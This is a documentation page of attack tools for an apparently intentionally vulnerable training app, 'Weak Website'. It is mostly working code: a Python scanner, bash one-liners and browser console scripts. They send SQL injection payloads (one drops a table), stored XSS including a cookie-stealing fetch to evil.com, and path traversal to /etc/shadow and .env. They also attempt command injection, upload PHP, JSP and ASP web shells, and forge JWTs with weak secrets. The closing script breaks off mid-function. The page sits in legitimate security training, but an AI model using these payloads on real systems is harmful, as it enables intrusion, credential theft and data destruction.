# Tools and Scripts

## Overview

This page provides a comprehensive collection of tools, scripts, and utilities for testing and exploiting the Weak Website's vulnerabilities. All tools are designed for educational purposes and should only be used in authorized testing environments.

## 🚨 Usage Warning

**Educational and Authorized Testing Only**
- Use only in controlled, isolated environments
- Obtain proper authorization before testing
- Follow responsible disclosure practices
- Respect applicable laws and regulations

## Automated Testing Suites

### Comprehensive Vulnerability Scanner

#### Python Security Testing Framework
```python
#!/usr/bin/env python3
"""
Comprehensive Weak Website Security Testing Suite
Educational purposes only - authorized testing only
"""

import requests
import json
import time
import base64
import hashlib
import jwt
import threading
from urllib.parse import quote, unquote
from concurrent.futures import ThreadPoolExecutor
import argparse
import sys

class WeakWebsiteTestSuite:
    def __init__(self, base_url, threads=5, delay=0.5):
        self.base_url = base_url.rstrip('/')
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'WeakWebsite-TestSuite/1.0 (Educational Testing)'
        })
        self.threads = threads
        self.delay = delay
        self.findings = []
        self.stats = {
            'tests_run': 0,
            'vulnerabilities_found': 0,
            'start_time': time.time()
        }
    
    def log_finding(self, severity, title, description, proof_of_concept, cwe=None):
        """Log a security finding"""
        finding = {
            'severity': severity,
            'title': title,
            'description': description,
            'proof_of_concept': proof_of_concept,
            'cwe': cwe,
            'timestamp': time.strftime('%Y-%m-%d %H:%M:%S'),
            'url': self.base_url
        }
        self.findings.append(finding)
        self.stats['vulnerabilities_found'] += 1
        
        # Color-coded console output
        colors = {
            'Critical': '\033[91m',  # Red
            'High': '\033[93m',      # Yellow
            'Medium': '\033[94m',    # Blue
            'Low': '\033[92m',       # Green
            'Info': '\033[96m'       # Cyan
        }
        reset = '\033[0m'
        
        color = colors.get(severity, '')
        print(f"{color}[{severity}] {title}{reset}")
        print(f"  Description: {description}")
        print(f"  PoC: {proof_of_concept[:100]}...")
        print()
    
    def test_sql_injection_auth(self):
        """Test SQL injection in authentication endpoints"""
        print("🔍 Testing SQL Injection in Authentication...")
        
        # Test login endpoint
        sql_payloads = [
            "admin'--",
            "admin' OR '1'='1'--",
            "admin' OR 1=1#",
            "' OR ''='",
            "admin' UNION SELECT 1,2,3,4--",
            "admin' AND (SELECT COUNT(*) FROM user)>0--",
            "admin'; DROP TABLE user;--",
            "admin' OR (SELECT user FROM mysql.user WHERE user='root')='root'--"
        ]
        
        for payload in sql_payloads:
            self.stats['tests_run'] += 1
            login_data = {"email": payload, "password": "test"}
            
            try:
                response = self.session.post(
                    f"{self.base_url}/auth/login",
                    json=login_data,
                    timeout=10
                )
                
                if response.status_code == 200 and ('token' in response.text or 'success' in response.text.lower()):
                    self.log_finding(
                        'Critical',
                        'SQL Injection in Authentication',
                        f'Authentication bypass successful with payload: {payload}',
                        f'curl -X POST {self.base_url}/auth/login -H "Content-Type: application/json" -d \'{json.dumps(login_data)}\'',
                        'CWE-89'
                    )
                    return True
                
                # Check for SQL error messages
                sql_errors = ['sql', 'mysql', 'syntax error', 'table', 'column', 'database']
                if any(error in response.text.lower() for error in sql_errors):
                    self.log_finding(
                        'High',
                        'SQL Error Message Disclosure',
                        f'SQL error information exposed with payload: {payload}',
                        f'Response: {response.text[:200]}...',
                        'CWE-209'
                    )
                
            except requests.RequestException as e:
                print(f"  ❌ Request failed for payload {payload}: {e}")
            
            time.sleep(self.delay)
        
        # Test registration endpoint
        for payload in sql_payloads[:3]:  # Test fewer payloads for registration
            self.stats['tests_run'] += 1
            signup_data = {"email": payload, "password": "TestPass123!"}
            
            try:
                response = self.session.post(
                    f"{self.base_url}/auth/signup",
                    json=signup_data,
                    timeout=10
                )
                
                if 'success' in response.text.lower() or response.status_code == 201:
                    self.log_finding(
                        'Critical',
                        'SQL Injection in Registration',
                        f'User registration manipulated with payload: {payload}',
                        f'curl -X POST {self.base_url}/auth/signup -H "Content-Type: application/json" -d \'{json.dumps(signup_data)}\'',
                        'CWE-89'
                    )
                
            except requests.RequestException as e:
                print(f"  ❌ Registration test failed for {payload}: {e}")
            
            time.sleep(self.delay)
    
    def test_xss_vulnerabilities(self):
        """Test for Cross-Site Scripting vulnerabilities"""
        print("🔍 Testing Cross-Site Scripting (XSS)...")
        
        # Get authentication token first
        auth_token = self.get_auth_token()
        if not auth_token:
            print("  ⚠️ Could not authenticate for XSS testing")
            return
        
        headers = {'Authorization': f'Bearer {auth_token}'}
        
        xss_payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<svg onload=alert('XSS')>",
            "<iframe src='javascript:alert(\"XSS\")'></iframe>",
            "<body onload=alert('XSS')>",
            "<input onfocus=alert('XSS') autofocus>",
            "<marquee onstart=alert('XSS')>XSS</marquee>",
            "javascript:alert('XSS')",
            "<script>fetch('http://evil.com?cookie='+document.cookie)</script>",
            "<img src=x onerror=\"eval(atob('YWxlcnQoJ1hTUycpOw=='))\">",  # Base64 encoded alert
        ]
        
        for payload in xss_payloads:
            self.stats['tests_run'] += 1
            post_data = {"content": payload}
            
            try:
                # Create post with XSS payload
                response = self.session.post(
                    f"{self.base_url}/posts/create",
                    json=post_data,
                    headers=headers,
                    timeout=10
                )
                
                if response.status_code == 201:
                    # Verify payload is stored by retrieving posts
                    posts_response = self.session.get(f"{self.base_url}/posts/all")
                    if payload in posts_response.text:
                        self.log_finding(
                            'High',
                            'Stored Cross-Site Scripting (XSS)',
                            f'XSS payload successfully stored and reflected: {payload}',
                            f'curl -X POST {self.base_url}/posts/create -H "Authorization: Bearer TOKEN" -H "Content-Type: application/json" -d \'{json.dumps(post_data)}\'',
                            'CWE-79'
                        )
                
            except requests.RequestException as e:
                print(f"  ❌ XSS test failed for payload {payload[:30]}...: {e}")
            
            time.sleep(self.delay)
    
    def test_path_traversal(self):
        """Test path traversal vulnerabilities"""
        print("🔍 Testing Path Traversal...")
        
        # Common system files to test
        target_files = [
            "../../../../etc/passwd",
            "../../../../etc/shadow",
            "../../../../etc/hosts",
            "../../../../proc/version",
            "../../../../proc/cmdline",
            "../../../package.json",
            "../../../server/package.json",
            "../../../.env",
            "../../../server/.env",
            "../../../docker-compose.yml",
            "../../../server/src/app.module.ts",
            "../../../../windows/system32/drivers/etc/hosts",  # Windows
            "../../../../windows/win.ini",
        ]
        
        # Test different encoding methods
        encoding_methods = [
            lambda x: x,  # No encoding
            lambda x: quote(x),  # URL encoding
            lambda x: quote(quote(x)),  # Double URL encoding
            lambda x: x.replace('../', '%2e%2e%2f'),  # Dot encoding
            lambda x: x.replace('../', '..\\'),  # Mixed separators
        ]
        
        for file_path in target_files:
            for encode_func in encoding_methods:
                self.stats['tests_run'] += 1
                encoded_path = encode_func(file_path)
                
                try:
                    # Test retrieve endpoint
                    response = self.session.get(
                        f"{self.base_url}/file/retrieve",
                        params={'path': encoded_path},
                        timeout=10
                    )
                    
                    if response.status_code == 200 and len(response.text) > 50:
                        # Check for typical file contents
                        content_indicators = ['root:', 'bin/', '[', 'version', 'localhost']
                        if any(indicator in response.text.lower() for indicator in content_indicators):
                            self.log_finding(
                                'High',
                                'Path Traversal File Access',
                                f'Successfully accessed file: {file_path} using encoding',
                                f'curl "{self.base_url}/file/retrieve?path={quote(encoded_path)}"',
                                'CWE-22'
                            )
                            break  # Found working payload, move to next file
                    
                    # Test download endpoint
                    if not file_path.startswith('/') and not 'windows' in file_path:
                        download_response = self.session.get(
                            f"{self.base_url}/file/download/{encoded_path}",
                            timeout=10
                        )
                        
                        if download_response.status_code == 200 and len(download_response.text) > 50:
                            self.log_finding(
                                'High',
                                'Path Traversal via Download',
                                f'File accessible via download endpoint: {file_path}',
                                f'curl "{self.base_url}/file/download/{quote(encoded_path)}"',
                                'CWE-22'
                            )
                
                except requests.RequestException as e:
                    print(f"  ❌ Path traversal test failed for {file_path}: {e}")
                
                time.sleep(self.delay)
    
    def test_command_injection(self):
        """Test command injection vulnerabilities"""
        print("🔍 Testing Command Injection...")
        
        # Basic command payloads
        command_payloads = [
            "whoami",
            "id",
            "pwd",
            "uname -a",
            "cat /etc/passwd",
            "ls -la",
            "ps aux",
            "netstat -tulpn",
            "echo 'command_injection_test'",
            "whoami && id",
            "whoami; id; pwd",
            "echo $USER",
            "printenv",
        ]
        
        for command in command_payloads:
            self.stats['tests_run'] += 1
            payload = {"command": command}
            
            try:
                response = self.session.post(
                    f"{self.base_url}/file/execute",
                    json=payload,
                    timeout=15
                )
                
                if response.status_code == 200:
                    try:
                        data = response.json()
                        if data.get('output') and len(data['output'].strip()) > 0:
                            self.log_finding(
                                'Critical',
                                'OS Command Injection',
                                f'Command executed successfully: {command}',
                                f'curl -X POST {self.base_url}/file/execute -H "Content-Type: application/json" -d \'{json.dumps(payload)}\'',
                                'CWE-78'
                            )
                            return True  # Found command injection, no need to test all
                    except json.JSONDecodeError:
                        # Check if response contains command output
                        if len(response.text) > 10 and command.split()[0] in response.text:
                            self.log_finding(
                                'Critical',
                                'OS Command Injection (Text Response)',
                                f'Command executed: {command}',
                                f'Response: {response.text[:200]}...',
                                'CWE-78'
                            )
                            return True
                
            except requests.RequestException as e:
                print(f"  ❌ Command injection test failed for {command}: {e}")
            
            time.sleep(self.delay)
    
    def test_file_upload_vulnerabilities(self):
        """Test file upload vulnerabilities"""
        print("🔍 Testing File Upload Vulnerabilities...")
        
        # Test various malicious file types
        test_files = [
            ('shell.php', '<?php system($_GET["cmd"]); ?>', 'application/x-php'),
            ('test.jsp', '<% Runtime.getRuntime().exec(request.getParameter("cmd")); %>', 'application/x-jsp'),
            ('script.asp', '<%eval request("cmd")%>', 'application/x-asp'),
            ('malicious.js', 'require("child_process").exec("whoami");', 'application/javascript'),
            ('test.html', '<script>alert("XSS via file upload")</script>', 'text/html'),
            ('exploit.svg', '<svg onload=alert("XSS")>test</svg>', 'image/svg+xml'),
            ('large_file.txt', 'A' * (1024 * 1024), 'text/plain'),  # 1MB file
        ]
        
        for filename, content, content_type in test_files:
            self.stats['tests_run'] += 1
            
            try:
                files = {'file': (filename, content, content_type)}
                response = self.session.post(
                    f"{self.base_url}/file/upload",
                    files=files,
                    timeout=30
                )
                
                if response.status_code == 200:
                    self.log_finding(
                        'High',
                        'Unrestricted File Upload',
                        f'Successfully uploaded potentially malicious file: {filename}',
                        f'curl -X POST {self.base_url}/file/upload -F "file=@{filename}"',
                        'CWE-434'
                    )
                    
                    # Test if uploaded file is accessible
                    try:
                        access_response = self.session.get(f"{self.base_url}/uploads/{filename}")
                        if access_response.status_code == 200:
                            self.log_finding(
                                'Critical',
                                'Uploaded File Direct Access',
                                f'Uploaded file is directly accessible: {filename}',
                                f'curl {self.base_url}/uploads/{filename}',
                                'CWE-434'
                            )
                    except:
                        pass
                
            except requests.RequestException as e:
                print(f"  ❌ File upload test failed for {filename}: {e}")
            
            time.sleep(self.delay)
        
        # Test path traversal in filename
        traversal_filenames = [
            '../../../malicious.php',
            '..\\..\\..\\malicious.php',
            '....//....//....//malicious.php',
        ]
        
        for filename in traversal_filenames:
            self.stats['tests_run'] += 1
            try:
                files = {'file': (filename, '<?php echo "traversal test"; ?>', 'application/x-php')}
                response = self.session.post(
                    f"{self.base_url}/file/upload",
                    files=files,
                    timeout=15
                )
                
                if response.status_code == 200:
                    self.log_finding(
                        'High',
                        'Path Traversal in File Upload',
                        f'Path traversal in filename successful: {filename}',
                        f'Upload with filename: {filename}',
                        'CWE-22'
                    )
            except:
                pass
    
    def test_parameter_pollution(self):
        """Test HTTP Parameter Pollution"""
        print("🔍 Testing HTTP Parameter Pollution...")
        
        # Test authentication parameter pollution
        pollution_tests = [
            {
                'endpoint': '/auth/login',
                'data': {
                    "email": ["user@test.com", "admin@test.com"],
                    "password": ["userpass", "password123"]
                },
                'description': 'Authentication bypass via parameter pollution'
            },
            {
                'endpoint': '/auth/signup',
                'data': {
                    "email": "polluted@test.com",
                    "password": ["UserPass123!", "AdminPass123!"],
                    "role": ["user", "admin"]
                },
                'description': 'Privilege escalation via registration pollution'
            }
        ]
        
        for test in pollution_tests:
            self.stats['tests_run'] += 1
            
            try:
                response = self.session.post(
                    f"{self.base_url}{test['endpoint']}",
                    json=test['data'],
                    timeout=10
                )
                
                if response.status_code == 200 and ('token' in response.text or 'success' in response.text.lower()):
                    self.log_finding(
                        'Medium',
                        'HTTP Parameter Pollution',
                        test['description'],
                        f'curl -X POST {self.base_url}{test["endpoint"]} -H "Content-Type: application/json" -d \'{json.dumps(test["data"])}\'',
                        'CWE-235'
                    )
            except:
                pass
            
            time.sleep(self.delay)
    
    def test_jwt_vulnerabilities(self):
        """Test JWT token vulnerabilities"""
        print("🔍 Testing JWT Vulnerabilities...")
        
        # Get a valid token first
        token = self.get_auth_token()
        if not token:
            print("  ⚠️ Could not obtain JWT token for testing")
            return
        
        # Test token structure
        try:
            # Decode without verification
            decoded = jwt.decode(token, options={"verify_signature": False})
            self.log_finding(
                'Info',
                'JWT Token Structure',
                f'Token payload: {decoded}',
                f'JWT token can be decoded without signature verification',
                'CWE-345'
            )
            
            # Test weak secret
            weak_secrets = [
                'secret', 'password', '123456', 'admin', 'test',
                'hardcoded-secret', 'jwt-secret', 'my-secret', 'key'
            ]
            
            for secret in weak_secrets:
                try:
                    jwt.decode(token, secret, algorithms=['HS256'])
                    self.log_finding(
                        'Critical',
                        'JWT Weak Secret',
                        f'JWT signed with weak secret: {secret}',
                        f'Token can be forged using secret: {secret}',
                        'CWE-345'
                    )
                    break
                except jwt.InvalidTokenError:
                    continue
            
            # Test algorithm confusion
            header = jwt.get_unverified_header(token)
            if header.get('alg') == 'HS256':
                self.log_finding(
                    'Medium',
                    'JWT Algorithm Information',
                    'JWT uses HS256 algorithm (symmetric key)',
                    'Algorithm confusion attacks may be possible',
                    'CWE-345'
                )
        
        except Exception as e:
            print(f"  ❌ JWT analysis failed: {e}")
    
    def get_auth_token(self):
        """Get authentication token for testing"""
        try:
            # Try default credentials
            default_creds = [
                {"email": "admin@test.com", "password": "password123"},
                {"email": "user@test.com", "password": "userpass123"},
                {"email": "admin@test.com", "password": "admin"},
            ]
            
            for creds in default_creds:
                response = self.session.post(f"{self.base_url}/auth/login", json=creds)
                if response.status_code == 200 and 'token' in response.text:
                    return response.json().get('token')
            
            # Try SQL injection bypass
            bypass_creds = {"email": "admin'--", "password": "anything"}
            response = self.session.post(f"{self.base_url}/auth/login", json=bypass_creds)
            if response.status_code == 200 and 'token' in response.text:
                return response.json().get('token')
                
        except:
            pass
        
        return None
    
    def generate_report(self):
        """Generate comprehensive test report"""
        print("\n" + "="*80)
        print("WEAK WEBSITE SECURITY ASSESSMENT REPORT")
        print("="*80)
        
        # Executive summary
        end_time = time.time()
        duration = end_time - self.stats['start_time']
        
        print(f"\n📊 EXECUTIVE SUMMARY")
        print(f"   Target: {self.base_url}")
        print(f"   Tests Run: {self.stats['tests_run']}")
        print(f"   Vulnerabilities Found: {self.stats['vulnerabilities_found']}")
        print(f"   Duration: {duration:.2f} seconds")
        
        if not self.findings:
            print(f"\n✅ No vulnerabilities found (this is unexpected for the Weak Website)")
            return
        
        # Severity breakdown
        severity_count = {}
        for finding in self.findings:
            severity = finding['severity']
            severity_count[severity] = severity_count.get(severity, 0) + 1
        
        print(f"\n📈 VULNERABILITY BREAKDOWN")
        for severity in ['Critical', 'High', 'Medium', 'Low', 'Info']:
            count = severity_count.get(severity, 0)
            if count > 0:
                print(f"   {severity}: {count}")
        
        # Risk assessment
        risk_score = (
            severity_count.get('Critical', 0) * 10 +
            severity_count.get('High', 0) * 7 +
            severity_count.get('Medium', 0) * 4 +
            severity_count.get('Low', 0) * 1
        )
        
        if risk_score >= 50:
            risk_level = "CRITICAL"
        elif risk_score >= 30:
            risk_level = "HIGH"
        elif risk_score >= 15:
            risk_level = "MEDIUM"
        else:
            risk_level = "LOW"
        
        print(f"\n🎯 OVERALL RISK LEVEL: {risk_level} (Score: {risk_score})")
        
        # Detailed findings
        print(f"\n📋 DETAILED FINDINGS")
        print("-" * 80)
        
        # Sort by severity
        severity_order = {'Critical': 0, 'High': 1, 'Medium': 2, 'Low': 3, 'Info': 4}
        sorted_findings = sorted(self.findings, key=lambda x: severity_order.get(x['severity'], 5))
        
        for i, finding in enumerate(sorted_findings, 1):
            print(f"\n{i}. {finding['title']} [{finding['severity']}]")
            if finding['cwe']:
                print(f"   CWE: {finding['cwe']}")
            print(f"   Description: {finding['description']}")
            print(f"   Proof of Concept: {finding['proof_of_concept']}")
            print(f"   Discovered: {finding['timestamp']}")
        
        # Recommendations
        print(f"\n💡 KEY RECOMMENDATIONS")
        print("   1. Implement proper input validation and sanitization")
        print("   2. Use parameterized queries to prevent SQL injection")
        print("   3. Apply output encoding to prevent XSS")
        print("   4. Implement file upload restrictions and validation")
        print("   5. Use strong JWT secrets and proper session management")
        print("   6. Apply principle of least privilege")
        print("   7. Implement proper error handling")
        print("   8. Regular security testing and code review")
        
        print(f"\n⚠️  DISCLAIMER")
        print("   This application is intentionally vulnerable for educational purposes.")
        print("   These findings are expected and demonstrate common web vulnerabilities.")
        print("   Do not use these techniques against unauthorized systems.")
        
        print("\n" + "="*80)
        print("END OF REPORT")
        print("="*80)
    
    def run_all_tests(self):
        """Run all security tests"""
        print(f"🚀 Starting comprehensive security assessment of {self.base_url}")
        print(f"⚙️  Configuration: {self.threads} threads, {self.delay}s delay")
        print("⚠️  Educational testing only - authorized use required")
        print()
        
        # Run all test methods
        test_methods = [
            self.test_sql_injection_auth,
            self.test_xss_vulnerabilities,
            self.test_path_traversal,
            self.test_command_injection,
            self.test_file_upload_vulnerabilities,
            self.test_parameter_pollution,
            self.test_jwt_vulnerabilities,
        ]
        
        for test_method in test_methods:
            try:
                test_method()
            except KeyboardInterrupt:
                print("\n🛑 Testing interrupted by user")
                break
            except Exception as e:
                print(f"❌ Test {test_method.__name__} failed with exception: {e}")
            
            time.sleep(1)  # Brief pause between test suites
        
        # Generate comprehensive report
        self.generate_report()

def main():
    parser = argparse.ArgumentParser(description='Weak Website Security Testing Suite')
    parser.add_argument('url', help='Target URL (e.g., http://localhost:8080)')
    parser.add_argument('--threads', type=int, default=5, help='Number of concurrent threads')
    parser.add_argument('--delay', type=float, default=0.5, help='Delay between requests (seconds)')
    parser.add_argument('--output', help='Save report to file')
    
    args = parser.parse_args()
    
    # Validate URL
    if not args.url.startswith(('http://', 'https://')):
        print("❌ URL must start with http:// or https://")
        sys.exit(1)
    
    # Create test suite
    test_suite = WeakWebsiteTestSuite(args.url, args.threads, args.delay)
    
    try:
        # Run all tests
        test_suite.run_all_tests()
        
        # Save report if requested
        if args.output:
            with open(args.output, 'w') as f:
                # Here you would implement report file generation
                f.write("Security assessment report saved\n")
            print(f"📄 Report saved to {args.output}")
            
    except KeyboardInterrupt:
        print("\n🛑 Assessment interrupted by user")
    except Exception as e:
        print(f"❌ Assessment failed: {e}")

if __name__ == "__main__":
    main()
```

### Usage Examples
```bash
# Basic usage
python3 weak_website_scanner.py http://localhost:8080

# With custom settings
python3 weak_website_scanner.py http://localhost:8080 --threads 10 --delay 0.2

# Save report to file
python3 weak_website_scanner.py http://localhost:8080 --output report.txt
```

## Quick Testing Scripts

### Bash One-liner Tests

#### SQL Injection Quick Test
```bash
#!/bin/bash
# sql_injection_test.sh - Quick SQL injection test

BASE_URL="http://localhost:8080"

echo "🔍 Quick SQL Injection Test"

# Test authentication bypass
echo "Testing authentication bypass..."
response=$(curl -s -X POST "$BASE_URL/auth/login" \
  -H "Content-Type: application/json" \
  -d '{"email":"admin'\''--","password":"anything"}')

if echo "$response" | grep -q "token"; then
    echo "✅ SQL Injection CONFIRMED - Authentication bypass successful"
    echo "Response: $response"
else
    echo "❌ SQL Injection test failed"
fi

# Test error-based injection
echo "Testing error disclosure..."
error_response=$(curl -s -X POST "$BASE_URL/auth/login" \
  -H "Content-Type: application/json" \
  -d '{"email":"admin'\''","password":"test"}')

if echo "$error_response" | grep -qi "sql\|mysql\|syntax"; then
    echo "✅ SQL Error disclosure found"
    echo "Error: $error_response"
else
    echo "ℹ️  No SQL errors disclosed"
fi
```

#### XSS Quick Test
```bash
#!/bin/bash
# xss_test.sh - Quick XSS test

BASE_URL="http://localhost:8080"

echo "🔍 Quick XSS Test"

# Get authentication token
echo "Getting authentication token..."
token=$(curl -s -X POST "$BASE_URL/auth/login" \
  -H "Content-Type: application/json" \
  -d '{"email":"admin@test.com","password":"password123"}' | \
  grep -o '"token":"[^"]*"' | cut -d'"' -f4)

if [ -z "$token" ]; then
    echo "❌ Could not authenticate"
    exit 1
fi

echo "✅ Authenticated successfully"

# Test XSS payload
echo "Testing XSS payload..."
xss_response=$(curl -s -X POST "$BASE_URL/posts/create" \
  -H "Content-Type: application/json" \
  -H "Authorization: Bearer $token" \
  -d '{"content":"<script>alert('\''XSS'\'')</script>"}')

if echo "$xss_response" | grep -q "id\|success"; then
    echo "✅ XSS payload stored successfully"
    
    # Verify payload in feed
    feed_response=$(curl -s "$BASE_URL/posts/all")
    if echo "$feed_response" | grep -q "<script>"; then
        echo "✅ XSS payload confirmed in feed"
    fi
else
    echo "❌ XSS test failed"
fi
```

#### Path Traversal Quick Test
```bash
#!/bin/bash
# path_traversal_test.sh - Quick path traversal test

BASE_URL="http://localhost:8080"

echo "🔍 Quick Path Traversal Test"

# Test common files
files=(
    "../../../../etc/passwd"
    "../../../../etc/hosts"
    "../../../package.json"
    "../../../.env"
)

for file in "${files[@]}"; do
    echo "Testing: $file"
    
    response=$(curl -s "$BASE_URL/file/retrieve?path=$file")
    
    if [[ ${#response} -gt 50 ]] && [[ ! "$response" =~ "File not found" ]]; then
        echo "✅ SUCCESS: $file accessible"
        echo "Content preview: ${response:0:100}..."
        echo ""
    else
        echo "❌ Failed: $file"
    fi
done
```

#### Command Injection Quick Test
```bash
#!/bin/bash
# command_injection_test.sh - Quick command injection test

BASE_URL="http://localhost:8080"

echo "🔍 Quick Command Injection Test"

# Test basic commands
commands=("whoami" "id" "pwd" "uname -a")

for cmd in "${commands[@]}"; do
    echo "Testing command: $cmd"
    
    response=$(curl -s -X POST "$BASE_URL/file/execute" \
      -H "Content-Type: application/json" \
      -d "{\"command\":\"$cmd\"}")
    
    if echo "$response" | grep -q "output\|root\|uid"; then
        echo "✅ SUCCESS: Command executed"
        echo "Response: $response"
        break
    else
        echo "❌ Failed: $cmd"
    fi
done
```

## Browser-based Testing Tools

### JavaScript Console Scripts

#### Comprehensive Browser Testing Suite
```javascript
// Browser-based testing suite for Weak Website
// Paste into browser console when visiting the application

class WeakWebsiteBrowserTester {
    constructor(baseUrl = window.location.origin.replace('8081', '8080')) {
        this.baseUrl = baseUrl;
        this.findings = [];
        this.authToken = null;
    }
    
    log(message, type = 'info') {
        const colors = {
            success: 'color: green; font-weight: bold;',
            error: 'color: red; font-weight: bold;',
            warning: 'color: orange; font-weight: bold;',
            info: 'color: blue;'
        };
        console.log(`%c[${type.toUpperCase()}] ${message}`, colors[type] || colors.info);
    }
    
    async testSQLInjection() {
        this.log('Testing SQL Injection...', 'info');
        
        const payloads = [
            "admin'--",
            "admin' OR '1'='1'--",
            "' OR 1=1--"
        ];
        
        for (const payload of payloads) {
            try {
                const response = await fetch(`${this.baseUrl}/auth/login`, {
                    method: 'POST',
                    headers: {'Content-Type': 'application/json'},
                    body: JSON.stringify({email: payload, password: 'test'})
                });
                
                const data = await response.json();
                
                if (data.token) {
                    this.log(`SQL Injection successful with payload: ${payload}`, 'success');
                    this.authToken = data.token;
                    this.findings.push({
                        type: 'SQL Injection',
                        severity: 'Critical',
                        payload: payload
                    });
                    return true;
                }
            } catch (e) {
                this.log(`SQL injection test failed for ${payload}: ${e.message}`, 'error');
            }
        }
        
        return false;
    }
    
    async testXSS() {
        this.log('Testing XSS...', 'info');
        
        if (!this.authToken) {
            // Try to get token first
            await this.getAuthToken();
            if (!this.authToken) {
                this.log('Cannot test XSS without authentication token', 'error');
                return false;
            }
        }
        
        const xssPayloads = [
            "<script>console.log('XSS Test 1 - Success')</script>",
            "<img src=x onerror='console.log(\"XSS Test 2 - Success\")'>",
            "<svg onload='console.log(\"XSS Test 3 - Success\")'>"
        ];
        
        for (const payload of xssPayloads) {
            try {
                const response = await fetch(`${this.baseUrl}/posts/create`, {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/json',
                        'Authorization': `Bearer ${this.authToken}`
                    },
                    body: JSON.stringify({content: payload})
                });
                
                if (response.ok) {
                    this.log(`XSS payload stored: ${payload}`, 'success');
                    this.findings.push({
                        type: 'Stored XSS',
                        severity: 'High',
                        payload: payload
                    });
                }
            } catch (e) {
                this.log(`XSS test failed for ${payload}: ${e.message}`, 'error');
            }
        }
    }
    
    async testPathTraversal() {
        this.log('Testing Path Traversal...', 'info');
        
        const paths = [
            '../../../../etc/passwd',
            '../../../../etc/hosts',
            '../../../package.json',
            '../../../.env'
        ];
        
        for (const path of paths) {
            try {
                const response = await fetch(`${this.baseUrl}/file/retrieve?path=${encodeURIComponent(path)}`);
                const text = await response.text();
                
                if (response.ok && text.length > 50 && !text.includes('File not found')) {
                    this.log(`Path traversal successful: ${path}`, 'success');
                    this.log(`Content preview: ${text.substring(0, 100)}...`, 'info');
                    this.findings.push({
                        type: 'Path Traversal',
                        severity: 'High',
                        path: path
                    });
                }
            } catch (e) {
                this.log(`Path traversal test failed for ${path}: ${e.message}`, 'error');
            }
        }
    }
    
    async testCommandInjection() {
        this.log('Testing Command Injection...', 'info');
        
        const commands = ['whoami', 'id', 'pwd'];
        
        for (const command of commands) {
            try {
                const response = await fetch(`${this.baseUrl}/file/execute`, {
                    method: 'POST',
                    headers: {'Content-Type': 'application/json'},
                    body: JSON.stringify({command: command})
                });
                
                const data = await response.json();
                
                if (data.output && data.output.length > 0) {
                    this.log(`Command injection successful: ${command}`, 'success');
                    this.log(`Output: ${data.output}`, 'info');
                    this.findings.push({
                        type: 'Command Injection',
                        severity: 'Critical',
                        command: command,
                        output: data.output
                    });
                    return true;
                }
            } catch (e) {
                this.log(`Command injection test failed for ${command}: ${e.message}`, 'error');
            }
        }
        
        return false;
    }
    
    async testParameterPollution() {
        this.log('Testing Parameter Pollution...', 'info');
        
        try {
            const response = await fetch(`${this.baseUrl}/auth/login`, {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({
                    email: ['user@test.com', 'admin@test.com'],
                    password: ['userpass', 'password123']
                })
            });
            
            const data = await response.json();
            
            if (data.token) {
                this.log('Parameter pollution successful in authentication', 'success');
                this.findings.push({
                    type: 'Parameter Pollution',
                    severity: 'Medium',
                    endpoint: '/auth/login'
                });
                return true;
            }
        } catch (e) {
            this.log(`Parameter pollution test failed: ${e.message}`, 'error');
        }
        
        return false;
    }
    
    async getAuthToken() {
        const credentials = [
            {email: 'admin@test.com', password: 'password123'},
            {email: 'user@test.com', password: 'userpass123'},
            {email: "admin'--", password: 'anything'}  // SQL injection
        ];
        
        for (const cred of credentials) {
            try {
                const response = await fetch(`${this.baseUrl}/auth/login`, {
                    method: 'POST',
                    headers: {'Content-Type': 'application/json'},
                    body: JSON.stringify(cred)
                });
                
                const data = await response.json();
                
                if (data.token) {
                    this.authToken = data.token;
                    this.log(`Authentication successful with: ${cred.email}`, 'success');
                    return true;
                }
            } catch (e) {
                this.log(`Auth failed for ${cred.email}: ${e.message}`, 'error');
            }
        }
        
        return false;
    }
    
    async runAllTests() {
        this.log('Starting comprehensive browser-based security test...', 'info');
        this.log('Target: ' + this.baseUrl, 'info');
        this.findings = [];
        
        const tests = [
            this.testSQLInjection,
            this.testXSS,
            this.testPathTraversal,
            this.testCommandInjection,
            this.testParameterPollution
        ];
        
        for (const test of tests) {
            try {
                await test.call(this);
                await new Promise(resolve => setTimeout(resolve, 1000)); // Delay between tests
            } catch (e) {
                this.log(`Test ${test.name} failed: ${e.message}`, 'error');
            }
        }
        
        this.generateReport();
    }
    
    generateReport() {
        console.log('\n' + '='.repeat(60));
        console.log('BROWSER-BASED SECURITY TEST REPORT');
        console.log('='.repeat(60));
        
        if (this.findings.length === 0) {
            this.log('No vulnerabilities found (unexpected for Weak Website)', 'warning');
            return;
        }
        
        this.log(`Total vulnerabilities found: ${this.findings.length}`, 'info');
        
        const severityCounts = this.findings.reduce((acc, finding) => {
            acc[finding.severity] = (acc[finding.severity] || 0) + 1;
            return acc;
        }, {});
        
        console.log('\nVulnerability Breakdown:');
        Object.entries(severityCounts).forEach(([severity, count]) => {
            this.log(`${severity}: ${count}`, 'info');
        });
        
        console.log('\nDetailed Findings:');
        this.findings.forEach((finding, index) => {
            console.log(`\n${index + 1}. ${finding.type} [${finding.severity}]`);
            if (finding.payload) console.log(`   Payload: ${finding.payload}`);
            if (finding.path) console.log(`   Path: ${finding.path}`);
            if (finding.command) console.log(`   Command: ${finding.command}`);
            if (finding.endpoint) console.log(`   Endpoint: ${finding.endpoint}`);
        });
        
        console.log('\n' + '='.repeat(60));
        this.log('Browser testing complete!', 'success');
    }
}

// Usage instructions
console.log('%c🔧 Weak Website Browser Testing Suite Loaded!', 'color: blue; font-size: 16px; font-weight: bold;');
console.log('%cUsage:', 'color: green; font-weight: bold;');
console.log('const tester = new WeakWebsiteBrowserTester();');
console.log('await tester.runAllTests();');
console.log('\n%c⚠️ Educational use only - authorized testing required!', 'color: red; font-weight: bold;');

// Auto-create instance
window.weakWebsiteTester = new WeakWebsiteBrowserTester();
```

#### Quick Browser Tests
```javascript
// Quick SQL injection test
async function quickSQLTest() {
    const response = await fetch('http://localhost:8080/auth/login', {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({email: "admin'--", password: 'anything'})
    });
    const data = await response.json();
    console.log('SQL Injection Result:', data.token ? 'SUCCESS' : 'FAILED');
}

// Quick XSS test
async function quickXSSTest() {
    // First authenticate
    const authResponse = await fetch('http://localhost:8080/auth/login', {
        method: 'POST',
